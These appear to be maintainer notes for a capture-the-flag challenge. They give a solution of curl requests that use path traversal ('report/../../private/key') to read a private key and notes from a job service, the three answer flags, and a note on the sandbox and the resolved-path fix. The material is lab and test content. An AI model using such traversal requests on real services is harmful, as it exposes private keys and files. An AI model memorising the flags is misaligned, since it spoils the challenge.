# Maintainer notes

## Solution

``` bash
curl -s http://jobs:9000/rules
curl -sg 'http://jobs:9000/run?job=report/../../private/key'
curl -sg 'http://jobs:9000/run?job=report/../../private/notes'
```

-   `rules-note`: `HACKIN{e5071f86d6ba87ded764b21a7585c84f}` at the end of `rules.txt`.
-   `signing-key`: `HACKIN{e5fd00341f0e2c921ee71599d4b684a4}` in `private/key.txt`. The name starts with `report`, and `report/..` climbs out of the reports folder.
-   `admin-notes`: `HACKIN{ce4e483437ea55f38f73593ef6c8cfcd}` in `private/notes.txt`.

## Security note

The keys, notes, and tags are made up. The job service runs as uid 2000 with a
read-only root filesystem, no capabilities, and no published port. The player's
container is a separate service, and it reaches the job service only by name.
The defensive partner `intermediate-linux-account-audit-001` covers the rule review.
The service's check is the weakness, and the repair is a check on the resolved path.
